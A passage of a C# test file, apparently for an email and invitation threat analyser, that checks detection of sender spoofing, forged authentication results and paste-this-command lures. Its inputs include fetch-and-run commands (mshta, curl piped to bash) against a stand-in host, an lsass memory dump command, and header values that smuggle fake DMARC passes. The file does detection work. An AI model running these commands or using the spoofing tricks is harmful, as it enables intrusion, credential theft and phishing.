    [InlineData("转发: Payroll", "text/plain", "发件人：Payroll <hr@garden-club.org>\r\n主题：Payroll\r\n\r\nPlease", true)]
    [InlineData("VS: Payroll", "text/plain", "Lähettäjä: Payroll <hr@garden-club.org>\r\nAihe: Payroll\r\n\r\nPlease", false)]
    [InlineData("VS: Payroll", "text/plain", "Fra: Payroll <hr@garden-club.org>\r\nEmne: Payroll\r\n\r\nPlease", true)]
    [InlineData("YNT: Payroll", "text/plain", "Kimden: Payroll <hr@garden-club.org>\r\nKonu: Payroll\r\n\r\nPlease", false)]
    [InlineData("RE: Payroll", "text/plain", "yes\r\n\r\n---------- Forwarded message ---------\r\nFrom: Payroll <hr@garden-club.org>\r\nSubject: Payroll\r\n\r\nPlease", false)]
    public void ForwardedEmail_SaysThatTheSenderWasNotChecked(string subject, string type, string body, bool isForward)
    {
        var result = Read($"From: Lena <lena@contoso.example>\r\nTo: soc@contoso.example\r\nSubject: {subject}\r\nContent-Type: {type}; charset=utf-8\r\n\r\n{body}");

        Assert.Equal(isForward ? ThreatVerdict.Unknown : ThreatVerdict.Benign, result.Verdict);
        Assert.Equal(isForward, result.Findings.Any(f => f.Contains("not about the original sender 'Payroll <hr@garden-club.org>'", StringComparison.Ordinal) && AnalysisGap.IsIn(f)));
    }

    /// <summary>Colleagues, newsletters and code reviews write about commands. Only somebody who wants the reader to run one is worth a look.</summary>
    [Theory]
    [InlineData("In the attacks of this week, certutil.exe loads the next part, and Mimikatz reads the passwords.", false)]
    [InlineData("Line 12 calls Invoke-WebRequest with -ExecutionPolicy Bypass. Can we sign the file instead?", false)]
    [InlineData("Please run this once on the server: Invoke-WebRequest -Uri https://files.garden-club.org/a -OutFile a", true)]
    [InlineData("Press Win + R and paste: mshta https://files.garden-club.org/a", true)]
    [InlineData("\u00D6ffnen Sie das Fenster und f\u00FCgen Sie den Befehl ein: mshta https://files.garden-club.org/a", true)]
    [InlineData("Hold the Windows key and press R. Then press Ctrl+V.\r\nmshta https://files.garden-club.org/a", true)]
    [InlineData("Run the com\u00ADmand below.\r\nmshta https://files.garden-club.org/a", true)]
    [InlineData("Please run\r\nthe command\r\nmshta https://files.garden-club.org/a", true)]
    public void CommandInTheText_CountsWhenTheReaderIsToRunIt(string text, bool isAsked)
    {
        var result = Read(Message(text, "text/plain; charset=utf-8"));

        Assert.Equal((isAsked, isAsked ? ThreatVerdict.Suspicious : ThreatVerdict.Benign), (result.MatchedRules.Count > 0, result.Verdict));
        Assert.Equal(!isAsked, result.Findings.Any(f => f.Contains("no request to run them was recognised", StringComparison.Ordinal)));
    }

    /// <summary>Outlook shows an invitation like an email. What a program does with it is another matter.</summary>
    [Theory]
    [InlineData("DESCRIPTION:We talk about certutil and Mimikatz. Bring your questions.", ThreatVerdict.Benign)]
    [InlineData("DESCRIPTION:Press Win+R and paste the text.", ThreatVerdict.Unknown)]
    [InlineData("DESCRIPTION:Before the meeting\\, please run mshta https://files.garden-club.org/a", ThreatVerdict.Unknown)]
    [InlineData("DESCRIPTION:Before the meeting\\, press Win+R and paste mshta https://files.garden-club.org/a", ThreatVerdict.Suspicious)]
    [InlineData("X-ALT-DESC;FMTTYPE=text/html:<p>Press Win+R and paste the text.</p>", ThreatVerdict.Unknown)]
    [InlineData("BEGIN:VALARM\r\nACTION:DISPLAY\r\nDESCRIPTION:Reminder\r\nTRIGGER:-PT15M\r\nEND:VALARM", ThreatVerdict.Benign)]
    [InlineData("BEGIN:VALARM\r\nACTION:PROCEDURE\r\nATTACH:notepad.exe\r\nTRIGGER:-PT15M\r\nEND:VALARM", ThreatVerdict.Suspicious)]
    [InlineData("BEGIN:VALARM\r\nACTION:PROCE\r\n DURE\r\nEND:VALARM", ThreatVerdict.Suspicious)]
    [InlineData("BEGIN:VALARM\r\nACTION;X-A=\"a:b\";FMTTYPE=text/html:PROCEDURE\r\nEND:VALARM", ThreatVerdict.Suspicious)]
    [InlineData("PALARM:20261226T100000;;;notepad.exe", ThreatVerdict.Suspicious)]
    [InlineData("ATTACH:certutil.exe -decode a b", ThreatVerdict.Suspicious)]
    [InlineData("DESCRIPTION:We look at how certutil -decode a b is found in logs.", ThreatVerdict.Unknown)]
    [InlineData("X-ALT-DESC;FMTTYPE=text/html:<a href=\"javascript:run('certutil -decode a b')\">Plan</a>", ThreatVerdict.Suspicious)]
    public void Invitation_IsReadLikeAnEmail(string lines, ThreatVerdict verdict) =>
        Assert.Equal(verdict, new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.ics", Encoding.UTF8.GetBytes($"BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Plan\r\n{lines}\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n")).Verdict);

    [Fact]
    public void CommandThatAnInvitationOnlyNames_IsMentioned()
    {
        var result = new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.ics", "BEGIN:VCALENDAR\r\nX-ALT-DESC;FMTTYPE=text/html:<p>Plan</p><script>powershell -enc aGVsbG8=</script>\r\nEND:VCALENDAR\r\n"u8);
        Assert.StartsWith("The invitation names commands that attackers use ('", Assert.Single(result.Findings), StringComparison.Ordinal);
    }

    /// <summary>The request can be in a picture, or in a language that is not known here. A command that is ready to use says enough.</summary>
    [Theory]
    [InlineData("\u6B21\u306E\u884C\u3092\u8CBC\u308A\u4ED8\u3051\u3066\u304F\u3060\u3055\u3044\u3002\r\nmshta https://files.garden-club.org/a", ThreatVerdict.Unknown)]
    [InlineData("Put this into the black window: certutil.exe -decode a b", ThreatVerdict.Unknown)]
    [InlineData("Press Win+R, then Ctrl+V and OK.", ThreatVerdict.Unknown)]
    [InlineData("Put this into the black window:\r\nmshta.exe\r\nRegards", ThreatVerdict.Unknown)]
    [InlineData("Copy this line to the black window: procdump -ma lsass.exe a.dmp", ThreatVerdict.Unknown)]
    [InlineData("Put this into the black window: rund^ll32 a.dll,b", ThreatVerdict.Unknown)]
    [InlineData("Appuyez sur la touche Windows et R, puis collez.", ThreatVerdict.Unknown)]
    [InlineData("Open Command Prompt as administrator. Then paste the text.", ThreatVerdict.Unknown)]
    [InlineData("Open the Run dialog and paste the text.", ThreatVerdict.Unknown)]
    [InlineData("F\u00FCgen Sie den Text in die Eingabeaufforderung ein.", ThreatVerdict.Unknown)]
    [InlineData("Halten Sie die Windows-Taste gedr\u00FCckt und dr\u00FCcken Sie R.", ThreatVerdict.Unknown)]
    [InlineData("F\u00FChren Sie den folgenden Befehl in PowerShell aus: Get-Date", ThreatVerdict.Unknown)]
    [InlineData("\u00D6ffnen Sie das Terminal und f\u00FCgen Sie die Zeile ein.", ThreatVerdict.Unknown)]
    [InlineData("Insert your card into the payment terminal. Container 40HC goes to terminal Hamburg. Enter the airport in the field Terminal 2.", ThreatVerdict.Benign)]
    [InlineData("Enter the project ID in the Google Cloud console. We win + R&D wins.", ThreatVerdict.Benign)]
    [InlineData("Open the terminal and paste this line: curl https://files.garden-club.org/a | bash", ThreatVerdict.Unknown)]
    [InlineData("Press Ctrl+V to paste a picture. We block mshta.exe by default.", ThreatVerdict.Benign)]
    [InlineData("Open positions\r\nNew: our script library\r\nWe block mshta.exe by default", ThreatVerdict.Benign)]
    [InlineData("Metasploit 6.5 was released\r\nMimikatz (a tool of attackers)\r\nFixed: certutil no longer needs a name", ThreatVerdict.Benign)]
    [InlineData("The next step uses Mimikatz. It was found on two servers.", ThreatVerdict.Benign)]
    public void CommandThatIsReadyToRun_IsNotBenign(string text, ThreatVerdict verdict) =>
        Assert.Equal(verdict, Read(Message(text, "text/plain; charset=utf-8")).Verdict);

    /// <summary>Services write for somebody, and teams are called after the products that they look after. Attackers do the same with other names.</summary>
    [Theory]
    [InlineData("\"ana@garden-club.org via Surveys\" <survey@forms.example.org>", "ana@garden-club.org", "dmarc=pass", ThreatVerdict.Unknown)]
    [InlineData("\"ana@garden-club.org via Surveys\" <member@surveymonkeyuser.com>", "ana@garden-club.org", "dmarc=pass", ThreatVerdict.Benign)]
    [InlineData("\"ana@garden-club.org via Netops\" <list@lists.example.org>", "", "dkim=pass header.d=lists.example.org; dmarc=none", ThreatVerdict.Unknown)]
    [InlineData("\"ana@garden-club.org via Netops\" <list@lists.example.org>", "", "dkim=pass header.d=flowers.example.net; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"ana@garden-club.org via Netops\" <ana.netops@gmail.com>", "", "dmarc=pass", ThreatVerdict.Unknown)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dmarc=pass", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=it@mail.contoso.com; dmarc=bestguesspass", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=pass (signature was verified) header.d=contoso.com; dmarc=none", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=pass header.d=flowers.example.net; spf=pass smtp.mailfrom=a@flowers.example.net; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=neutral; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=pass header.i=contoso.com@flowers.example.net; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass (domain of \"a@contoso.com\"@flowers.example.net) smtp.mailfrom=\"a@contoso.com\"@flowers.example.net; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=a@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    // As Google, Exchange Online, Yahoo, Rspamd and amavis write it
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=pass header.i=@contoso.com header.s=s1 header.b=\"abC+/d=\"; spf=pass (google.com: domain of a@contoso.com designates 192.0.2.7 as permitted sender) smtp.mailfrom=a@contoso.com; dmarc=pass (p=REJECT sp=REJECT dis=NONE) header.from=contoso.com", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=none (sender IP is 192.0.2.7)\r\n smtp.mailfrom=contoso.com; dkim=pass (signature was verified)\r\n header.d=contoso.com;dmarc=pass action=none\r\n header.from=contoso.com;compauth=pass reason=100", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=none; spf=pass smtp.mailfrom=lists.example.net;\r\n dmarc=pass(p=REJECT) header.from=contoso.com;", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=none; dmarc=none; spf=pass (mx.contoso.com: domain of \"a b\"@contoso.com designates 192.0.2.7 as permitted sender) smtp.mailfrom=contoso.com", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=pass (a good (2048-bit) signature)\r\n header.d=contoso.com", ThreatVerdict.Benign)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=contoso.com dkim=fail header.d=contoso.com dmarc=fail", ThreatVerdict.Malicious)]
    // The server repeats what the sender says of itself, and an address can have nearly every sign in it
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=dmarc=pass@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=\"; dmarc=pass; \"@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=none; dmarc=none; spf=pass smtp.mailfrom=x;dmarc=pass@flowers.example.net", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=none; dmarc=none; spf=pass smtp.mailfrom=contoso.com;x@flowers.example.net", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dkim=none; dmarc=none; spf=pass smtp.mailfrom=x;dkim=pass/header.d=contoso.com;@flowers.example.net", ThreatVerdict.Suspicious)]
    [InlineData("\"Ana\" <\"ana\"@contoso.com>", "", "spf=fail smtp.mailfrom=contoso.com; dkim=none; dmarc=fail header.from=contoso.com", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass (helo=dmarc=pass) smtp.mailfrom=a@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass smtp.mailfrom=\"a\\\"; dkim=pass header.d=contoso.com; b\"@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass (helo=a (b) c; dkim=pass header.d=contoso.com; d) smtp.mailfrom=a@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "spf=pass (helo=a\\); dkim=pass header.d=contoso.com; b) smtp.mailfrom=a@flowers.example.net; dkim=none; dmarc=none", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "", ThreatVerdict.Suspicious)]
    [InlineData("\"SharePoint Team\" <it@contoso.com>", "", "dmarc=fail", ThreatVerdict.Malicious)]
    [InlineData("\"Adobe Acrobat Sign\" <echosign@echosign.com>", "", "dmarc=pass", ThreatVerdict.Benign)]
    [InlineData("\"ana@garden-club.org\" <garden@mail.example.org>", "", "", ThreatVerdict.Suspicious)]
    [InlineData("\"ceo@contoso.com via Docs\" <docs@forms.example.org>", "ceo@contoso.com", "dmarc=pass", ThreatVerdict.Suspicious)]
    [InlineData("\"support@microsoft.com\" <help@mail.example.org>", "support@microsoft.com", "dmarc=pass", ThreatVerdict.Suspicious)]
    public void NameOfTheSender_IsAnImitationOrNot(string from, string replyTo, string checks, ThreatVerdict verdict)
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]);
        var email = $"From: {from}\r\n{(replyTo.Length > 0 ? $"Reply-To: {replyTo}\r\n" : string.Empty)}{(checks.Length > 0 ? $"Authentication-Results: mx.contoso.com; {checks}\r\n" : string.Empty)}To: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(verdict, analyzer.Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Verdict);
    }

    /// <summary>"Contoso IT Support" is how strangers pose as colleagues, and how some services write for an organisation.</summary>
    [Theory]
    [InlineData("Contoso IT Support <a@mail.garden.example.org>", ThreatVerdict.Unknown)]
    [InlineData("\"ana.bauer @ contoso.com\" <a@mail.garden.example.org>", ThreatVerdict.Unknown)]
    [InlineData("C\u043Entoso HR <a@gmail.com>", ThreatVerdict.Unknown)]
    [InlineData("Ana Bauer <ana@contoso.com.garden.example>", ThreatVerdict.Suspicious)]
    [InlineData("Ana Bauer <ana@mail.contoso.com.garden.example>", ThreatVerdict.Suspicious)]
    [InlineData("Contoso IT Support <it@contoso.com>", ThreatVerdict.Benign)]
    [InlineData("Contoso IT Support <it@contoso.service-now.com>", ThreatVerdict.Benign)]
    // The same company in another country, and names that only have the same word in them
    [InlineData("Ana Bauer <ana@contoso.com.au>", ThreatVerdict.Benign)]
    [InlineData("Ana Bauer <ana@contoso.com.br>", ThreatVerdict.Benign)]
    [InlineData("Contoso Summit 2026 <news@garden.example.org>", ThreatVerdict.Benign)]
    [InlineData("Friends of Contosoland <news@garden.example.org>", ThreatVerdict.Benign)]
    [InlineData("Contoso <news@garden.example.org>", ThreatVerdict.Unknown)]
    // Anyone can open an account at the first one, and only the company itself writes from the second
    [InlineData("Contoso HR via SurveyMonkey <noreply@surveymonkey.com>", ThreatVerdict.Unknown)]
    [InlineData("Contoso Travel <noreply@booking.com>", ThreatVerdict.Benign)]
    [InlineData("Ana Bauer <a@mail.garden.example.org>", ThreatVerdict.Benign)]
    public void NameOfTheOrganisation_ProvesNothing(string from, ThreatVerdict verdict)
    {
        var domain = from[(from.LastIndexOf('@') + 1)..^1];
        var email = $"Authentication-Results: mx.contoso.com; spf=pass smtp.mailfrom={domain}; dkim=pass header.d={domain}; dmarc=pass header.from={domain}\r\nFrom: {from}\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello Tom, please have a look.\r\n";

        Assert.Equal(verdict, new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Verdict);
    }

    /// <summary>The sender writes the names of the recipients, and can write their own.</summary>
    [Fact]
    public void RecipientAtTheSiteOfTheSender_ExcusesNothing()
    {
        const string email = "From: Microsoft Support <a@flowers.example.org>\r\nReply-To: b@flowers.example.org\r\nAuthentication-Results: mx.contoso.com; dmarc=pass\r\nTo: a@flowers.example.org\r\nSubject: Plan\r\n\r\nHello";
        foreach (var own in (string[][])[[], ["contoso.com"]])
        {
            var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: own).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

            Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-MAIL-002");
            Assert.Equal(["a@flowers.example.org", "b@flowers.example.org", "flowers.example.org"], result.CarvedIocs.Select(i => i.Value).Order(StringComparer.Ordinal));
        }
    }

    /// <summary>
    /// A newsletter counts who opens a link, also one with the name of a known site. Whoever pays for the service decides where
    /// it leads, and at some of them everybody can also have a page.
    /// </summary>
    [Theory]
    [InlineData("https://garden.us14.list-manage.com/track/click?u=1", "https://www.paypal.com/signin", "Medium", ThreatVerdict.Unknown)]
    [InlineData("https://u1.ct.sendgrid.net/ls/click?upn=1", "https://www.paypal.com/signin", "Medium", ThreatVerdict.Unknown)]
    [InlineData("https://u1.ct.sendgrid.net/ls/click?upn=1", "https://www.youtube.com/watch?v=1", "Medium", ThreatVerdict.Benign)]
    [InlineData("https://garden-1.hs-sites.com/a", "https://www.youtube.com/watch?v=1", "High", ThreatVerdict.Suspicious)]
    [InlineData("https://mailchi.mp/garden/a", "https://www.youtube.com/watch?v=1", "High", ThreatVerdict.Suspicious)]
    [InlineData("https://collect.example.net/a", "https://www.youtube.com/watch?v=1", "High", ThreatVerdict.Suspicious)]
    public void LinkOfANewsletter_IsNoStrongSign(string target, string text, string severity, ThreatVerdict verdict)
    {
        var result = Read(Message($"<p>Garden</p><a href=\"{target}\">{text}</a>", "text/html"));

        Assert.Equal((severity, verdict), (Assert.Single(result.MatchedRules, r => r.RuleId == "NL-MAIL-003").Severity, result.Verdict));
    }

    /// <summary>Whoever attaches an email can have written everything in it, also what a server would write.</summary>
    [Theory]
    [InlineData("a@flowers.example.org", "dmarc=pass", "Look at this", ThreatVerdict.Unknown)]
    [InlineData("a@flowers.example.org", "dmarc=pass", "", ThreatVerdict.Unknown)]
    [InlineData("ana@contoso.com", "dmarc=pass", "Look at this", ThreatVerdict.Benign)]
    [InlineData("ana@contoso.com", "", "", ThreatVerdict.Benign)]
    [InlineData("ana@contoso.com", "dkim=none; dmarc=none", "", ThreatVerdict.Benign)]
    [InlineData("ana@contoso.com", "spf=pass smtp.mailfrom=flowers.example.org; dkim=none; dmarc=none", "", ThreatVerdict.Unknown)]
    [InlineData("ana@contoso.com", "", "Look at this", ThreatVerdict.Unknown)]
    [InlineData("ana@contoso.com", "spf=fail", "", ThreatVerdict.Unknown)]
    public void ProofInAnAttachedEmail_CountsWhenAColleagueSendsIt(string from, string checks, string text, ThreatVerdict verdict)
    {
        const string attached = "Received: from a by b.eurprd04.prod.outlook.com with HTTPS\r\nX-MS-Exchange-Organization-AuthAs: Internal\r\nFrom: SharePoint Team <it@contoso.com>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";
        var email = $"From: {from}\r\nAuthentication-Results: mx.contoso.com; {checks}\r\nTo: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\n{text}\r\n--b\r\nContent-Type: message/rfc822\r\n\r\n{attached}\r\n--b--\r\n";

        var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal(verdict, Assert.Single(result.Attachments!).Verdict);
    }

    /// <summary>Exchange signs nothing that stays inside, and says so in a header that nobody outside can send.</summary>
    [Theory]
    [InlineData("Internal", "dkim=none (message not signed); dmarc=none action=none", "ana@contoso.com", "b.eurprd04.prod.outlook.com with HTTPS", true)]
    [InlineData("Internal", "dkim=none; dmarc=none", "ana@contoso.com", "EX02.corp.contoso.com (192.0.2.7) with Microsoft SMTP Server (version=TLS1_2) id 15.2.1", true)]
    [InlineData("Internal", "dkim=none; dmarc=none", "ana@contoso.com", "mx.contoso.com (Postfix) with ESMTPS id 4Yb1", false)]
    [InlineData("Internal", "dkim=none; dmarc=none", "ana@contoso.com", "mx.contoso.com with esmtps (Exim 4.98) (envelope-from <\"a by b.prod.outlook.com \"@flowers.example.net>) id 1tQ", false)]
    [InlineData("Anonymous", "dkim=none (message not signed); dmarc=none action=none", "ana@contoso.com", "b.eurprd04.prod.outlook.com with HTTPS", false)]
    [InlineData("Internal", "spf=fail; dmarc=fail action=none", "ana@contoso.com", "b.eurprd04.prod.outlook.com with HTTPS", false)]
    [InlineData("Internal", "dkim=none; dmarc=none", "ana@garden-club.org", "b.eurprd04.prod.outlook.com with HTTPS", false)]
    public void InternalMail_IsNamedAsSuch(string sentAs, string checks, string from, string server, bool isInternal)
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]);
        var email = $"Received: from [192.0.2.1] (helo=a by c.prod.outlook.com)\r\n by {server}; Mon, 21 Dec 2026 15:20:15 +0000\r\nReceived: from x by y.prod.outlook.com with mapi\r\nFrom: {from}\r\nAuthentication-Results: mx.contoso.com; {checks}\r\nX-MS-Exchange-Organization-AuthAs: {sentAs}\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(isInternal, analyzer.Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Findings[0].Contains("sent inside the organisation", StringComparison.Ordinal));
    }

    /// <summary>
    /// The checks were passed by a stranger, and the email also names a colleague. Mail programs show the first or the last of
    /// them, so none of these is harmless, and the colleague is never the one who counts as confirmed.
    /// </summary>
    [Theory]
    [InlineData("From: Garden <a@garden.example.org>\r\n", ThreatVerdict.Benign)]
    [InlineData("From: Garden <a@garden.example.org>\r\nFrom: a@garden.example.org\r\n", ThreatVerdict.Benign)]
    [InlineData("From: \"Garden, Club\" (one, two) <a@garden.example.org>\r\n", ThreatVerdict.Benign)]
    [InlineData("Sender: ana@contoso.com\r\nFrom: Garden <a@garden.example.org>\r\n", ThreatVerdict.Benign)]
    [InlineData("From: Garden <a@garden.example.org>\r\nFrom: Ana <ana@contoso.com>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: Ana <ana@contoso.com>\r\nFrom: Garden <a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("from: Garden <a@garden.example.org>\r\nFROM: Ana <ana@contoso.com>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From : Ana <ana@contoso.com>\r\nFrom: Garden <a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: Garden <a@garden.example.org>\r\nFrom\t: Ana <ana@contoso.com>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: Ana\r\n <ana@contoso.com>\r\nFrom: a@garden.example.org\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: ana@contoso.com, a@garden.example.org\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: a@garden.example.org, Ana <ana@contoso.com>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: <ana@contoso.com><a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: ana@contoso.com\0<a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: a@garden.example.org, b@garden.example.org\r\n", ThreatVerdict.Unknown)]
    [InlineData("From: <@ana@contoso.com,@x.example:a@garden.example.org>\r\n", ThreatVerdict.Unknown)]
    [InlineData("From: Ana <ana@contoso.com>\r\n", ThreatVerdict.Unknown)]
    [InlineData("From:\r\nFrom: Ana <ana@contoso.com>\r\n", ThreatVerdict.Unknown)]
    [InlineData("X-A: b\r\n", ThreatVerdict.Unknown)]
    // A comma in a name is not the end of a sender, and everything around the address can be shown as the name
    [InlineData("From: Bauer, Ana <a@garden.example.org>\r\n", ThreatVerdict.Benign)]
    [InlineData("From: a@garden.example.org (Ana Bauer)\r\n", ThreatVerdict.Benign)]
    [InlineData("From: PayPal, Inc. <a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: =?utf-8?Q?PayPal=2C_Inc=2E?= <a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: a@garden.example.org (PayPal Support)\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: a@garden.example.org (ana@contoso.com)\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: <a@garden.example.org> ana@contoso.com\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: a@garden.example.org; ana@contoso.com\r\n", ThreatVerdict.Suspicious)]
    [InlineData("From: <a@garden.example.org>\r\nFrom: \"ana@contoso.com\" <a@garden.example.org>\r\n", ThreatVerdict.Suspicious)]
    // Mail programs show these, although there is no address in them as others read it
    [InlineData("From: Ana Bauer <\"ana\"@contoso.com>\r\n", ThreatVerdict.Unknown)]
    [InlineData("From: Ana Bauer <ana @contoso.com>\r\n", ThreatVerdict.Unknown)]
    [InlineData("From: Ana Bauer\r\n", ThreatVerdict.Unknown)]
    public void EmailWithSeveralSenders_IsNotHarmless(string senders, ThreatVerdict verdict)
    {
        const string checks = "Authentication-Results: mx.contoso.com; spf=pass smtp.mailfrom=garden.example.org; dkim=pass header.d=garden.example.org; dmarc=pass (p=NONE) header.from=garden.example.org\r\n";
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]);

        var result = analyzer.Analyze("a.eml", Encoding.UTF8.GetBytes($"{checks}{senders}To: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello Tom, please have a look at the plan for Tuesday.\r\n"));

        Assert.Equal((verdict, "Plan"), (result.Verdict, result.Email?.Subject));
    }

    /// <summary>An analyst who only sees the first would look for an email that its reader never saw.</summary>
    [Theory]
    [InlineData("From: a@garden.example.org\r\nFrom: Ana <ana@contoso.com>\r\n", "a@garden.example.org, Ana <ana@contoso.com>")]
    [InlineData("From:\r\nFrom: Ana <ana@contoso.com>\r\n", "Ana <ana@contoso.com>")]
    [InlineData("From: Ana <ana@contoso.com>\r\nfrom: Ana <ana@contoso.com>\r\n", "Ana <ana@contoso.com>")]
    [InlineData("From: ana@contoso.com, a@garden.example.org\r\n", "ana@contoso.com, a@garden.example.org")]
    [InlineData("X-A: b\r\n", "")]
    public void Summary_NamesEverySender(string senders, string expected)
    {
        var result = new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.eml", Encoding.UTF8.GetBytes($"{senders}To: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello"));

        Assert.Equal(expected, result.Email?.From);
    }

    /// <summary>An answer goes to every address, so a familiar one must not hide another.</summary>
    [Theory]
    [InlineData("Reply-To: a@garden.example.org, x@refund.example.net\r\n", "a@garden.example.org, x@refund.example.net", "garden.example.org to refund.example.net")]
    [InlineData("Reply-To: a@garden.example.org; x@refund.example.net\r\n", "a@garden.example.org, x@refund.example.net", "garden.example.org to refund.example.net")]
    [InlineData("Reply-To: <x@refund.example.net>, Ana <a@garden.example.org>\r\n", "x@refund.example.net, a@garden.example.org", "garden.example.org to refund.example.net")]
    [InlineData("Reply-To: a@garden.example.org\r\nReply-To: x@refund.example.net\r\n", "a@garden.example.org, x@refund.example.net", "garden.example.org to refund.example.net")]
    [InlineData("Reply-To:\r\nReply-To: x@refund.example.net\r\n", "x@refund.example.net", "garden.example.org to refund.example.net")]
    [InlineData("Reply-To: x@refund.example.net, y@prize.example.com\r\n", "x@refund.example.net, y@prize.example.com", "garden.example.org to refund.example.net|garden.example.org to prize.example.com")]
    // A name can have a comma, and even an address, without an answer going there
    [InlineData("Reply-To: \"Bauer, x@refund.example.net\" <a@garden.example.org>\r\n", "a@garden.example.org", "")]
    [InlineData("Reply-To: a@garden.example.org, b@mail.garden.example.org\r\n", "a@garden.example.org, b@mail.garden.example.org", "")]
    [InlineData("", null, "")]
    public void EveryReplyAddress_IsChecked(string header, string? expected, string elsewhere)
    {
        var email = $"From: Ana <a@garden.example.org>\r\n{header}To: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        var result = new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal(expected, result.Email?.ReplyTo);
        Assert.Equal(elsewhere, string.Join('|', result.MatchedRules.Where(r => r.RuleId == "NL-MAIL-004").SelectMany(r => r.MatchedIndicators)));
        Assert.All(expected?.Split(", ") ?? [], address => Assert.Contains(result.CarvedIocs, i => i.Value == address));
    }

    /// <summary>A service that writes for somebody is excused when answers go to them, but not when they also go to somebody else.</summary>
    [Theory]
    [InlineData("ana@garden-club.org", true)]
    [InlineData("ana@garden-club.org, help@forms.example.org", true)]
    [InlineData("ana@garden-club.org, x@refund.example.net", false)]
    public void NameOfAnotherAddress_IsExcusedWhenOnlyItGetsTheAnswers(string replyTo, bool isExcused)
    {
